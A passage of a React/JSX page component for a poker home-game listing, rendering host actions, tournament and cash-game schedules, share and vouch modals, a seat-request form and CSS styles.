            {host?.id && (
              <button
                id="hgs-message-host-btn"
                className="hgs-ghost-btn"
                onClick={handleMessageHost}
                disabled={messageBusy}
                aria-busy={messageBusy}
                title={`Message ${host.display_name || 'Host'}`}
              >
                Message Host
              </button>
            )}
            {host?.id && currentUserId && currentUserId !== host.id && (
              <button
                id="hgs-add-friend-btn"
                className="hgs-ghost-btn"
                onClick={handleAddFriend}
                disabled={friendBusy || friendState !== 'none'}
                title={friendState === 'friends' ? 'Already Friends' : friendState === 'pending' ? 'Request Sent' : `Add ${host.display_name || 'Host'} As Friend`}
              >
                {friendState === 'friends' ? '✓ Friends' : friendState === 'pending' ? 'Request Sent' : friendBusy ? '…' : 'Add Friend'}
              </button>
            )}
            <button
              className={'hgs-follow-btn' + (isFollowing || followPending ? ' hgs-follow-btn-on' : '')}
              onClick={handleFollowToggle}
              disabled={followBusy}
              aria-pressed={isFollowing || followPending}
              aria-label={isFollowing ? 'Unfollow This Home Game' : followPending ? 'Withdraw Your Follow Request' : 'Follow This Home Game'}
            >
              {followBusy ? '…' : (isFollowing ? '✓ Following' : followPending ? '✓ Requested' : '+ Follow')}
            </button>
            <button
              id="hgs-vouch-btn"
              className={'hgs-vouch-btn' + (hasVouched ? ' hgs-vouch-btn-on' : '')}
              onClick={handleVouchToggle}
              disabled={vouchBusy}
              aria-pressed={hasVouched}
              title={hasVouched ? 'Remove Your Vouch' : 'Vouch For This Game'}
            >
              {vouchBusy ? '…' : (
                <>
                  <svg width="14" height="14" viewBox="0 0 24 24" fill={hasVouched ? 'currentColor' : 'none'} stroke="currentColor" strokeWidth="2.5" strokeLinecap="round" strokeLinejoin="round"><path d="M14 9V5a3 3 0 0 0-3-3l-4 9v11h11.28a2 2 0 0 0 2-1.7l1.38-9a2 2 0 0 0-2-2.3H14z"/><path d="M7 22H4a2 2 0 0 1-2-2v-7a2 2 0 0 1 2-2h3"/></svg>
                  {hasVouched ? 'Vouched' : 'Vouch'}
                </>
              )}
            </button>
            {!group.is_private && <button className="hgs-ghost-btn" onClick={handleShare}>
              {copyState || 'Share'}
            </button>}
            {followError && <span className="hgs-follow-err">{followError}</span>}
          </div>
        </div>

        <div className="hgs-body">
          <div className="hgs-col-main">
            {currentUserId && canSeeSeatList && group.id && (
              <a className="hgs-ghost-btn" href={`/room-live?group=${encodeURIComponent(group.id)}`}>Watch Room</a>
            )}
            <HomeGameLineup key={String(isFollowing) + memberStatus} groupId={group.id} userId={currentUserId} area={[page.city, page.state].filter(Boolean).join(', ')} />
            <HomeCommunity key={"community"+String(isFollowing) + memberStatus} groupId={group.id} userId={currentUserId} />
            {(group.description || group.tagline) && (
              <section className="hgs-section">
                <h2>About</h2>
                <p>{group.description || group.tagline}</p>
              </section>
            )}

            {/* Dan-fix/tournament-buildout: tournaments (format='tournament')
                surface in their own section above cash games. Tournaments use
                the shared TournamentList component which renders structure,
                buy-in, starting stack, and entries-cap. The Upcoming Games
                section below now shows only cash games to avoid duplication. */}
            {/* onView is required: TournamentList's public-mode footer renders
                only when `hostHref || onView`, so without it every tournament
                card was informational with no button at all — cash games got
                "Pick a Seat" and tournaments got a dead end. */}
            <div id="upcoming-tournaments" style={{scrollMarginTop:96}}>
            <TournamentList
              tournaments={(upcoming_games || []).filter((g) => g.format === 'tournament')}
              mode="public"
              title="Upcoming Tournaments"
              onView={openRequestSeatForTournament}
            />
            </div>

            <section className="hgs-section">
              <h2>Upcoming Games</h2>
              {upcoming_games.length === 0 && <p className="hgs-next-note">No Confirmed Date Yet. {isFollowing ? 'Following This Group' : followPending ? 'Follow Request Pending' : <a href="#home-actions">Follow This Group For Updates</a>}</p>}
              {(upcoming_games || []).filter((g) => g.format !== 'tournament').length === 0 ? (
                (group.settings?.tables?.length > 0 || group.settings?.tournaments?.length > 0) ? (
                  <div className="hgs-empty" style={{ textAlign: 'left', padding: '24px', background: 'rgba(255,255,255,0.02)', border: '1px solid rgba(255,255,255,0.05)', borderRadius: '12px' }}>
                    <h3 style={{ fontSize: '16px', color: '#fff', marginBottom: '8px' }}>Regular Schedule</h3>
                    <p style={{ color: '#9ca3af', marginBottom: '16px' }}>{group.settings.schedule_summary || formatSchedule(group)}</p>
                    <div style={{ display: 'flex', flexDirection: 'column', gap: '16px' }}>
                      {group.settings.tables?.length > 0 && (
                        <div>
                          <strong style={{ color: '#22d3ee', display: 'block', marginBottom: '8px', fontSize: '14px' }}>Cash Games</strong>
                          <div style={{ display: 'flex', flexWrap: 'wrap', gap: '8px' }}>
                            {group.settings.tables.map((t, idx) => (
                              <span key={idx} style={{ padding: '4px 10px', background: 'rgba(34,211,238,0.1)', border: '1px solid rgba(34,211,238,0.2)', borderRadius: '6px', fontSize: '13px', color: '#22d3ee', fontWeight: '500' }}>
                                {GAME_TYPE_LABELS[t.game_type] || t.game_type?.toUpperCase() || 'Poker'} {t.stakes}
                              </span>
                            ))}
                          </div>
                        </div>
                      )}
                      {group.settings.tournaments?.length > 0 && (
                        <div>
                          <strong style={{ color: '#22d3ee', display: 'block', marginBottom: '8px', fontSize: '14px' }}>Tournaments</strong>
                          <div style={{ display: 'flex', flexWrap: 'wrap', gap: '8px' }}>
                            {group.settings.tournaments.map((t, idx) => {
                              const dayStr = t.day 
                                ? (t.day.charAt(0).toUpperCase() + t.day.slice(1).toLowerCase())
                                : '';
                              const timeStr = t.scheduled_time || t.time ? ` · ${t.scheduled_time || t.time}` : '';
                              return (
                                <span key={idx} style={{ padding: '4px 10px', background: 'rgba(34,211,238,0.1)', border: '1px solid rgba(34,211,238,0.2)', borderRadius: '6px', fontSize: '13px', color: '#e2e8f0', fontWeight: '500' }}>
                                  {dayStr && <span style={{ color: '#22d3ee', marginRight: '4px' }}>{dayStr}</span>}
                                  {t.name}{timeStr}{t.buy_in ? ` · $${t.buy_in}` : ''}
                                </span>
                              );
                            })}
                          </div>
                        </div>
                      )}
                    </div>
                  </div>
                ) : (
                  <div className="hgs-empty">Ask The Host About The Next Game.</div>
                )
              ) : (
                <div className="hgs-games-list">
                  {(upcoming_games || []).filter((g) => g.format !== 'tournament').map((g) => {
                    const closed = seatRequestsClosed(g);
                    const seatsLeft = closed ? null : availableSeats(g);
                    const dparts = formatDate(g.scheduled_date).split(' ');
                    return (
                      <div key={g.id} className="hgs-game-card" id={'event-' + g.id}>
                        <div className="hgs-game-date">
                          <div className="hgs-game-mon">{dparts[1] || ''}</div>
                          <div className="hgs-game-day">{dparts[2] || ''}</div>
                          <div className="hgs-game-dow">{dparts[0] || ''}</div>
                        </div>
                        <div className="hgs-game-body">
                          <h3>{g.title || `${GAME_TYPE_LABELS[g.game_type] || g.game_type?.toUpperCase() || ''} ${g.stakes || ''}`.trim()}</h3>
                          <div className="hgs-game-meta">
                            {g.start_time && <span>{formatTime(g.start_time)}</span>}
                            {g.stakes && <span>· {g.stakes}</span>}
                            {seatsLeft !== null && <span>· {seatsLeft} seat{seatsLeft === 1 ? '' : 's'} Left</span>}
                            {g.neighborhood && <span>· {g.neighborhood}</span>}
                          </div>
                          {!closed && <button type="button" className="hgs-ghost-btn" onClick={async () => {
                            if (!await mayShare(g.id)) return;
                            const copied = await safeCopyToClipboard(shareUrl + '?seatEvent=' + encodeURIComponent(g.id));
                            if (copied) toast.success('Game Link Copied');
                            else toast.error('Could Not Copy Game Link');
                          }}>Copy Game Link</button>}
                          {g.description && <p className="hgs-game-desc">{g.description}</p>}
                        </div>
                        <button
                          className="hgs-game-rsvp"
                          onClick={() => openRequestSeat(g)}
                          disabled={closed}
                          aria-label={closed ? 'Seat Requests Closed' : `Pick A Seat At ${g.title || 'This Game'}`}
                        >
                          {closed ? 'Seat Requests Closed' : 'Pick A Seat'}
                        </button>
                      </div>
                    );
                  })}
                </div>
              )}
            </section>

            {mutualRegulars > 0 && (
              <section className="hgs-section" role="status">
                <p style={{ margin: 0, color: '#86DAFF', fontWeight: 700 }}>
                  {mutualRegulars} {mutualRegulars === 1 ? 'Regular' : 'Regulars'} From Your Other Home Games Play Here
                </p>
              </section>
            )}
            {group?.settings?.house_rules && (
              <section className="hgs-section">
                <HouseRulesSummary houseRules={group.settings.house_rules} />
              </section>
            )}
            <PlayerPhase3Panel
              groupId={group?.id}
              nextGame={Array.isArray(data?.upcoming_games) ? data.upcoming_games[0] : null}
              groupName={group?.name || page?.name || 'Home Game'}
              areaLabel={[group?.city, group?.state].filter(Boolean).join(', ')}
              roomTimezone={group?.timezone || 'America/Chicago'}
              currentUserId={currentUserId}
              isMember={memberStatus === 'approved'}
              seatDestination={seatDestination}
            />
            {!group?.is_private && page?.slug && (
              <section className="hgs-section">
                <a
                  href={`webcal://smarter.poker/api/public/home-games/${encodeURIComponent(page.slug)}/calendar.ics`}
                  className="hgs-ghost-btn"
                  style={{ display: 'inline-flex', alignItems: 'center', minHeight: 44 }}
                >
                  Subscribe To Live Group Calendar
                </a>
              </section>
            )}

            {posts.length > 0 && (
              <section className="hgs-section">
                <h2>Recent Posts</h2>
                <div className="hgs-posts">
                  {posts.map((p) => (
                    <article key={p.id} className="hgs-post">
                      <header>
                        <strong>{p.author?.display_name || 'Host'}</strong>
                        <time>{new Date(p.created_at).toLocaleDateString('en-US', { month: 'short', day: 'numeric' })}</time>
                        {p.is_pinned && <span className="hgs-post-pin">Pinned</span>}
                      </header>
                      <p><PokerCardText text={p.content} /></p>
                      {Array.isArray(p.media_urls) && p.media_urls.filter(safeImageUrl).length > 0 && (
                        <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(140px, 1fr))', gap: 8, marginTop: 10 }}>
                          {p.media_urls.map(safeImageUrl).filter(Boolean).slice(0, 4).map((src, idx) => (
                            <img
                              key={src + idx}
                              src={src}
                              alt={`${page.name} Post Photo ${idx + 1}`}
                              loading="lazy"
                              decoding="async"
                              style={{ width: '100%', maxHeight: 220, objectFit: 'cover', borderRadius: 8 }}
                            />
                          ))}
                        </div>
                      )}
                      <footer>
                        <span>{p.like_count || 0} Likes</span>
                        <span>·</span>
                        <span>{p.comment_count || 0} Comments</span>
                      </footer>
                    </article>
                  ))}
                </div>
              </section>
            )}
          </div>

          <aside className="hgs-col-side">
            <section className="hgs-section hgs-card">
              <h2>Schedule</h2>
              <dl className="hgs-kv">
                {group.settings?.tables?.length > 0 ? (
                  <div>
                    <dt>Cash Games</dt>
                    <dd>
                      {group.settings.tables.map((t, idx) => (
                        <div key={idx}>{GAME_TYPE_LABELS[t.game_type] || t.game_type?.toUpperCase() || 'Poker'} {t.stakes}</div>
                      ))}
                    </dd>
                  </div>
                ) : (
                  <div><dt>Game</dt><dd>{formatStakesLine(group)}</dd></div>
                )}
                {group.settings?.tournaments?.length > 0 && (
                  <div>
                    <dt>Tournaments</dt>
                    <dd>
                      {group.settings.tournaments.map((t, idx) => (
                        <div key={idx}>{t.name} {t.buy_in ? `($${t.buy_in})` : ''}</div>
                      ))}
                    </dd>
                  </div>
                )}
                {(group.settings?.schedule_summary || formatSchedule(group)) && <div><dt>Schedule</dt><dd>{group.settings?.schedule_summary || formatSchedule(group)}</dd></div>}
                {group.typical_time && !group.settings?.schedule_summary && <div><dt>Time</dt><dd>{formatTime(group.typical_time)}</dd></div>}
                {(group.typical_buyin_min || group.typical_buyin_max) && (
                  <div>
                    <dt>Buy-In</dt>
                    <dd>
                      {group.typical_buyin_min && group.typical_buyin_max
                        ? `$${group.typical_buyin_min} - $${group.typical_buyin_max}`
                        : group.typical_buyin_min
                          ? `$${group.typical_buyin_min}+`
                          : `Up To $${group.typical_buyin_max}`}
                    </dd>
                  </div>
                )}
                {(() => {
                    // max_players is a single group-level column: the total cap
                    // for the whole game, NOT a per-table seat count. Multiplying
                    // it by the table count double-counted the cap (18-player
                    // group with 2 tables rendered as "36"). Show the cap as-is
                    // and use the table count only as context.
                    const totalMax = group.max_players || null;
                    if (!totalMax) return null;
                    // num_tables: count configured cash-game tables from settings (fallback: 1)
                    const numTables = group.settings?.tables?.length || 1;
                    const detail = numTables > 1 ? ` (Across ${numTables} Tables)` : '';
                    return <div><dt>Max Players</dt><dd>{totalMax}{detail}</dd></div>;
                })()}
                {group.contact_phone && (
                  <div>
                    <dt>Phone</dt>
                    <dd>
                      <a href={`tel:${group.contact_phone.replace(/\D/g, '')}`} style={{ color: 'inherit' }}>
                        {group.contact_phone}
                      </a>
                    </dd>
                  </div>
                )}
                {group.website_url && !/^(?:javascript|data|vbscript):/i.test(String(group.website_url).trim()) && (
                  <div>
                    <dt>Website</dt>
                    <dd>
                      <a
                        href={/^https?:\/\//i.test(String(group.website_url).trim()) ? String(group.website_url).trim() : `https://${String(group.website_url).trim()}`}
                        target="_blank"
                        rel="noopener noreferrer"
                        style={{ color: '#22d3ee', wordBreak: 'break-all' }}
                      >
                        {String(group.website_url).trim().replace(/^https?:\/\//i, '').replace(/\/$/, '')}
                      </a>
                    </dd>
                  </div>
                )}
              </dl>
            </section>

            {!group.is_private && <section className="hgs-section hgs-card">
              <h2>Share</h2>
              <div className="hgs-share-url">{shareUrl.replace(/^https?:\/\//, '')}</div>
              <button className="hgs-ghost-btn hgs-full" onClick={copyShareUrl}>
                {copyState || 'Copy Link'}
              </button>
            </section>}

            <FaqSection
              title={`Frequently Asked Questions About ${page.name}`}
              faqs={buildHomeGameFaqs(data)}
              id="home-game-faq"
            />

            <div className="hgs-footer-link">
              <button type="button" aria-label="Back To Previous Page" onClick={() => typeof window !== 'undefined' && window.history.length > 1 ? window.history.back() : router.push('/hub/poker-near-me/venues')} className="hgs-back-btn">
                ← Back
              </button>
            </div>
          </aside>
        </div>

        <div style={{ maxWidth: 1060, margin: '0 auto', padding: '0 16px' }}>
          <HomeGameSeoFooterKit
            canonicalPath={`/hub/home-games/${page.slug || ''}`}
            title={`${page.name || 'Local Poker Home Game'} On Smarter.Poker`}
            slug={`game-${page.slug || 'listing'}`}
            summary={`${page.name || 'This Poker Home Game'} Is Listed Free On Smarter.Poker Home Games With Zero Rake. Hosts And Recurring Poker Leagues Can Upgrade To Club Commander Home Game Software ($49 A Month After A $1 First Month) For Smart TV Blind Clocks, Seat Waitlists, And Season Standings.`}
          />
        </div>

        <HamburgerMenu isOpen={menuOpen} onClose={() => setMenuOpen(false)} worldKey="hub" />

        {/* Keep all three dialogs outside the isolated page and above the fixed navigation. */}
        {/* ── Vouchers Modal ──────────────────────────────────────────── */}
        {vouchersModalOpen && createPortal(
          <div
            className="hgs-seat-backdrop"
            role="dialog"
            aria-modal="true"
            aria-label="Players Who Vouched"
            onClick={(e) => { if (e.target === e.currentTarget) setVouchersModalOpen(false); }}
          >
            <div className="hgs-vouchers-modal" ref={modalRef} tabIndex={-1}>
              <div className="hgs-seat-header">
                <h2 className="hgs-seat-title" style={{fontSize:'18px'}}>
                  <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="#22d3ee" strokeWidth="2.5" style={{marginRight:8,verticalAlign:'middle'}}><path d="M9 12l2 2 4-4m6 2a9 9 0 11-18 0 9 9 0 0118 0z" strokeLinecap="round" strokeLinejoin="round"/></svg>
                  {vouchCount} {vouchCount === 1 ? 'Player' : 'Players'} Vouched
                </h2>
                <button className="hgs-seat-close" onClick={() => setVouchersModalOpen(false)} aria-label="Close">×</button>
              </div>
              <p style={{fontSize:'13px',color:'rgba(255,255,255,.5)',margin:'0 0 16px',lineHeight:'1.5'}}>
                These Players Have Personally Vouched For This Home Game.
              </p>
              {vouchers.length === 0 ? (
                <div className="hgs-empty">No Vouches Yet. Be The First!</div>
              ) : (
                <div className="hgs-vouchers-list">
                  {vouchers.map((v) => (
                    <div key={v.user_id} className="hgs-voucher-row">
                      <div className="hgs-voucher-avatar">
                        <img
                          src={resolveAvatarDisplay(safeImageUrl(v.avatar_url), v.display_name || 'Player')}
                          alt=""
                          loading="lazy"
                          onError={handleAvatarImageError}
                        />
                      </div>
                      <div className="hgs-voucher-info">
                        <strong>{v.display_name}</strong>
                        <span>{new Date(v.vouched_at).toLocaleDateString('en-US', { month: 'short', day: 'numeric', year: 'numeric' })}</span>
                      </div>
                      <div className="hgs-voucher-check">
                        <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#22d3ee" strokeWidth="2.5" strokeLinecap="round" strokeLinejoin="round"><polyline points="20 6 9 17 4 12"/></svg>
                      </div>
                    </div>
                  ))}
                </div>
              )}
              <button
                className={'hgs-vouch-btn hgs-full' + (hasVouched ? ' hgs-vouch-btn-on' : '')}
                style={{marginTop:'16px',justifyContent:'center'}}
                onClick={() => { setVouchersModalOpen(false); handleVouchToggle(); }}
                disabled={vouchBusy}
              >
                {vouchBusy ? '…' : (hasVouched ? '✓ You Vouched - Remove' : '+ Add Your Vouch')}
              </button>
            </div>
          </div>, document.body
        )}

        {/* ── Share Modal ──────────────────────────────────────────────── */}
        {shareModalOpen && createPortal(
          <div
            className="hgs-seat-backdrop"
            role="dialog"
            aria-modal="true"
            aria-label="Share This Home Game"
            onClick={(e) => { if (e.target === e.currentTarget) setShareModalOpen(false); }}
          >
            <div className="hgs-vouchers-modal" style={{ maxWidth: '380px' }} ref={modalRef} tabIndex={-1}>
              <div className="hgs-seat-header">
                <h2 className="hgs-seat-title" style={{ fontSize: '18px' }}>Share {page.name}</h2>
                <button className="hgs-seat-close" onClick={() => setShareModalOpen(false)} aria-label="Close">×</button>
              </div>
              <div style={{ display: 'flex', flexDirection: 'column', gap: '10px', padding: '16px 0 0' }}>
                {/* Share to Smarter.Poker Feed */}
                <button
                  disabled={sharing || sharePosted} onClick={handleShareToFeed}
                  style={{ display: 'flex', alignItems: 'center', gap: '12px', background: 'rgba(34,211,238,0.08)', border: '1px solid rgba(34,211,238,0.25)', borderRadius: '10px', padding: '12px 16px', color: '#e2e8f0', cursor: 'pointer', fontSize: '14px', fontWeight: '600', textAlign: 'left' }}
                >
                  <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="#22d3ee" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round"><path d="M21 15a2 2 0 0 1-2 2H7l-4 4V5a2 2 0 0 1 2-2h14a2 2 0 0 1 2 2z"/></svg>
                  <div>
                    <div>{sharePosted ? '✓ Posted To Feed!' : sharing ? 'Posting…' : 'Post Publicly To Smarter.Poker'}</div>
                    <div style={{ fontSize: '12px', color: '#64748b', fontWeight: 400 }}>Share With The Community</div>
                  </div>
                </button>
                {/* Twitter/X */}
                <a
                  href={`https://twitter.com/intent/tweet?text=${encodeURIComponent(`Check Out ${page.name} - A Poker Home Game! `)}&url=${encodeURIComponent(shareUrl)}`}
                  target="_blank"
                  rel="noopener noreferrer"
                  style={{ display: 'flex', alignItems: 'center', gap: '12px', background: 'rgba(255,255,255,0.04)', border: '1px solid rgba(255,255,255,0.1)', borderRadius: '10px', padding: '12px 16px', color: '#e2e8f0', textDecoration: 'none', fontSize: '14px', fontWeight: '600' }}
                >
                  <svg width="22" height="22" viewBox="0 0 24 24" fill="#e2e8f0"><path d="M18.244 2.25h3.308l-7.227 8.26 8.502 11.24H16.17l-4.714-6.231-5.401 6.231H2.748l7.73-8.835L1.254 2.25H8.08l4.256 5.622zm-1.161 17.52h1.833L7.084 4.126H5.117z"/></svg>
                  <div>
                    <div>Share On X (Twitter)</div>
                    <div style={{ fontSize: '12px', color: '#64748b', fontWeight: 400 }}>Post To Your Followers</div>
                  </div>
                </a>
                {/* Facebook */}
                <a
                  href={`https://www.facebook.com/sharer/sharer.php?u=${encodeURIComponent(shareUrl)}`}
                  target="_blank"
                  rel="noopener noreferrer"
                  style={{ display: 'flex', alignItems: 'center', gap: '12px', background: 'rgba(255,255,255,0.04)', border: '1px solid rgba(255,255,255,0.1)', borderRadius: '10px', padding: '12px 16px', color: '#e2e8f0', textDecoration: 'none', fontSize: '14px', fontWeight: '600' }}
                >
                  <svg width="22" height="22" viewBox="0 0 24 24" fill="#1877F2"><path d="M24 12.073c0-6.627-5.373-12-12-12s-12 5.373-12 12c0 5.99 4.388 10.954 10.125 11.854v-8.385H7.078v-3.47h3.047V9.43c0-3.007 1.792-4.669 4.533-4.669 1.312 0 2.686.235 2.686.235v2.953H15.83c-1.491 0-1.956.925-1.956 1.874v2.25h3.328l-.532 3.47h-2.796v8.385C19.612 23.027 24 18.062 24 12.073z"/></svg>
                  <div>
                    <div>Share On Facebook</div>
                    <div style={{ fontSize: '12px', color: '#64748b', fontWeight: 400 }}>Share With Friends</div>
                  </div>
                </a>
                {/* Copy Link */}
                <button
                  onClick={async () => { await copyShareUrl(); setTimeout(() => setShareModalOpen(false), 1200); }}
                  style={{ display: 'flex', alignItems: 'center', gap: '12px', background: 'rgba(255,255,255,0.04)', border: '1px solid rgba(255,255,255,0.1)', borderRadius: '10px', padding: '12px 16px', color: '#e2e8f0', cursor: 'pointer', fontSize: '14px', fontWeight: '600', textAlign: 'left' }}
                >
                  <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="#94a3b8" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"/><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"/></svg>
                  <div>
                    <div>{copyState || 'Copy Link'}</div>
                    <div style={{ fontSize: '12px', color: '#64748b', fontWeight: 400 }}>{shareUrl.replace(/^https?:\/\//, '')}</div>
                  </div>
                </button>
              </div>
            </div>
          </div>, document.body
        )}

        {/* ── Request-Seat Modal ───────────────────────────────────────── */}
        {seatEvent && createPortal(
          <div
            className="hgs-seat-backdrop"
            role="dialog"
            aria-modal="true"
            aria-labelledby="hgs-seat-title"
            onClick={(e) => { if (e.target === e.currentTarget) closeRequestSeat(); }}
          >
            <div className="hgs-seat-modal hgs-seat-modal-wide" ref={modalRef} tabIndex={-1}>
              <div className="hgs-seat-header">
                <div>
                  <h2 id="hgs-seat-title" className="hgs-seat-title">
                    {seatEvent.title || `${GAME_TYPE_LABELS[seatEvent.game_type] || ''} ${seatEvent.stakes || ''}`.trim() || 'Pick A Seat'}
                  </h2>
                  <p className="hgs-seat-sub">
                    {formatDate(seatEvent.scheduled_date)}
                    {seatEvent.start_time ? ` · ${formatTime(seatEvent.start_time)}` : ''}
                    {seatEvent.neighborhood ? ` · ${seatEvent.neighborhood}` : ''}
                  </p>
                </div>
                <button
                  type="button"
                  className="hgs-seat-close"
                  aria-label="Close"
                  onClick={closeRequestSeat}
                >
                  ×
                </button>
              </div>
              {canSeeSeatList && !seatRequestResult ? (
                <HomeGameLineup embedded groupId={group.id} eventId={seatEvent.id} area={[page.city, page.state].filter(Boolean).join(', ')}
                  userId={currentUserId} pickerOptions={{ isHost: false }} />
              ) : memberStatus === 'banned' ? (
                <div className="hgs-seat-request">
                  <p className="hgs-seat-request-lead">
                    Seat Requests Are Unavailable For This Account.
                  </p>
                </div>
              ) : membershipError ? (
                <div className="hgs-seat-request">
                  <p role="alert">Could Not Check Membership.</p>
                  <button type="button" className="hgs-ghost-btn" onClick={()=>router.reload()}>Try Again</button>
                </div>
              ) : memberStatus === null ? (
                <div className="hgs-seat-request">
                  <p className="hgs-seat-request-lead">Checking Your Membership…</p>
                </div>
              ) : seatRequestResult ? (
                <div className="hgs-seat-request">
                  <p className="hgs-seat-request-lead">
                    {seatRequestResult.response === 'waitlist'
                      ? 'You Are On The Waitlist For This Game.'
                      : seatRequestResult.confirmed ? 'Seat Confirmed.' : 'Your Seat Request Has Been Sent.'}
                  </p>
                  <p className="hgs-seat-request-note">
                    {seatRequestResult.confirmed ? 'Contact The Host Directly For The Address.'
                      : 'Wait For Confirmation Before Travelling. Contact The Host Directly For The Address.'}
                  </p>
                  <button type="button" className="hgs-ghost-btn hgs-full" onClick={closeRequestSeat}>
                    Done
                  </button>
                </div>
              ) : (
                <div className="hgs-seat-request">
                  <p className="hgs-seat-request-lead">
                    {memberStatus === 'pending'
                      ? 'Your Membership Is Awaiting Host Approval.'
                      : 'The Live Seat List Is For Members Of This Home Game.'}
                  </p>
                  <p className="hgs-seat-request-note">
                    Request A Seat Without Joining First. A Request Does Not Guarantee A Seat.
                  </p>
                  {selectedGuestLimit > 0 && (
                    <>
                      <label className="hgs-seat-request-label" htmlFor="hgs-seat-request-guests">
                        Bringing Guests?
                      </label>
                      <select
                        id="hgs-seat-request-guests"
                        className="hgs-seat-request-input"
                        value={seatRequestGuestCount}
                        onChange={(e) => {
                          const count = Math.max(0, Math.min(selectedGuestLimit, Number.parseInt(e.target.value, 10) || 0));
                          setSeatRequestGuestCount(count);
                          if (count === 0) setSeatRequestGuestNames('');
                        }}
                      >
                        <option value={0}>No Guests</option>
                        {Array.from({ length: selectedGuestLimit }, (_, index) => (
                          <option key={index + 1} value={index + 1}>
                            {index + 1} Guest{index === 0 ? '' : 's'}
                          </option>
                        ))}
                      </select>
                      {seatRequestGuestCount > 0 && (
                        <>
                          <label className="hgs-seat-request-label" htmlFor="hgs-seat-request-guest-names">
                            Guest Names (Optional, Comma Separated)
                          </label>
                          <input
                            id="hgs-seat-request-guest-names"
                            className="hgs-seat-request-input"
                            value={seatRequestGuestNames}
                            onChange={(e) => setSeatRequestGuestNames(e.target.value.slice(0, 809))}
                            maxLength={809}
                            placeholder="Alex, Jamie"
                            autoComplete="off"
                          />
                        </>
                      )}
                    </>
                  )}
                  <label className="hgs-seat-request-label" htmlFor="hgs-seat-request-note">
                    Add A Note For The Host (Optional)
                  </label>
                  <textarea
                    id="hgs-seat-request-note"
                    className="hgs-seat-request-input"
                    value={seatRequestNote}
                    onChange={(e) => setSeatRequestNote(e.target.value.slice(0, 500))}
                    maxLength={500}
                    rows={3}
                    placeholder="Anything The Host Should Know?"
                  />
                  <PaymentSafetyNotice />
                  <AgeConfirmation checked={ageConfirmed} onChange={setAgeConfirmed} />
                  <button
                    type="button"
                    className="hgs-primary-btn hgs-full"
                    onClick={submitSeatRequest}
                    disabled={seatRequestBusy}
                  >
                    {seatRequestBusy ? 'Sending…' : 'Request A Seat'}
                  </button>
                </div>
              )}
            </div>
          </div>, document.body
        )}

        </main>

        <style suppressHydrationWarning dangerouslySetInnerHTML={{ __html: pageStyles }} />
      </div>
    </>
  );
}

const pageStyles = `
.hgs-page{min-height:100vh;background:linear-gradient(180deg,#0a0f1c 0%,#050810 100%);color:#fff;font-family:"Inter",-apple-system,sans-serif;padding-bottom:12px}
.hgs-notfound{min-height:60vh;display:flex;flex-direction:column;align-items:center;justify-content:center;text-align:center;padding:40px 20px}
.hgs-notfound h1{font-size:24px;margin:0 0 8px}
.hgs-notfound p{color:rgba(255,255,255,.6);margin-bottom:20px;max-width:420px}
.hgs-cover{position:relative;height:220px;width:100%;overflow:hidden;background:linear-gradient(135deg,#1e293b,#0f172a)}
.hgs-cover-img{width:100%;height:100%;object-fit:cover}
.hgs-cover-fallback{width:100%;height:100%;background:linear-gradient(135deg,#0d2137 0%,#0a1628 50%,#050810 100%)}
.hgs-cover-fade{position:absolute;inset:0;background:linear-gradient(180deg,rgba(10,15,28,0) 40%,rgba(10,15,28,.85) 100%)}
.hgs-header{max-width:1100px;margin:-60px auto 0;padding:0 20px;display:flex;align-items:flex-end;gap:20px;flex-wrap:wrap;position:relative;z-index:2}
.hgs-avatar{width:128px;height:128px;border-radius:16px;background:#111827;border:4px solid #050810;overflow:hidden;flex-shrink:0;box-shadow:0 8px 24px rgba(0,0,0,.5)}
.hgs-avatar img{width:100%;height:100%;object-fit:cover}
.hgs-avatar-fallback{width:100%;height:100%;display:flex;align-items:center;justify-content:center;font-size:56px;font-weight:900;color:#22d3ee;background:#0d1f33}
.hgs-header-info{flex:1;min-width:260px}
.hgs-name{font-size:28px;font-weight:900;margin:0 0 4px;letter-spacing:-.5px}
.hgs-meta{color:rgba(255,255,255,.65);font-size:14px;margin:0 0 10px}
.hgs-stats{display:flex;gap:18px;flex-wrap:wrap;font-size:13px;color:rgba(255,255,255,.5)}
.hgs-stats strong{color:#fff;font-weight:700;margin-right:4px}
#home-actions{scroll-margin-top:100px}
.hgs-next-note{padding:14px 16px;color:#edf6ff;background:linear-gradient(#123461,#061733);border:1px solid #7296b7;border-radius:14px;box-shadow:inset 0 1px #d6edff52,0 4px 12px #0007}
.hgs-next-note a{color:#baddff;text-decoration:underline}
.hgs-cta-row{display:flex;gap:8px;flex-wrap:wrap}
.hgs-primary-btn{padding:10px 18px;background:linear-gradient(135deg,#0ea5e9,#0284c7);color:#fff;border:none;border-radius:8px;font-size:13px;font-weight:800;letter-spacing:.5px;cursor:pointer;box-shadow:0 4px 14px rgba(14,165,233,.3);display:inline-block;text-decoration:none;transition:transform .15s}
.hgs-primary-btn:active{filter:brightness(1.18)}
.hgs-ghost-btn{padding:10px 18px;background:rgba(255,255,255,.08);color:#fff;border:1px solid rgba(255,255,255,.15);border-radius:8px;font-size:13px;font-weight:700;cursor:pointer}
.hgs-ghost-btn:hover{background:rgba(255,255,255,.14)}
.hgs-follow-btn{padding:10px 18px;background:rgba(14,165,233,.12);color:#38bdf8;border:1.5px solid rgba(14,165,233,.4);border-radius:8px;font-size:13px;font-weight:800;letter-spacing:.3px;cursor:pointer;transition:all .15s;display:inline-flex;align-items:center;gap:4px}
.hgs-follow-btn:hover:not(:disabled){background:rgba(14,165,233,.22);border-color:rgba(14,165,233,.6)}
.hgs-follow-btn:disabled{opacity:.5;cursor:not-allowed}
.hgs-follow-btn-on{background:rgba(14,165,233,.25);color:#fff;border-color:#0ea5e9}
.hgs-follow-btn-on:hover:not(:disabled){background:rgba(14,165,233,.35);border-color:#0ea5e9}
.hgs-follow-err{color:#f87171;font-size:12px;padding:6px 10px;background:rgba(248,113,113,.08);border:1px solid rgba(248,113,113,.2);border-radius:6px;align-self:center}
.hgs-full{width:100%}
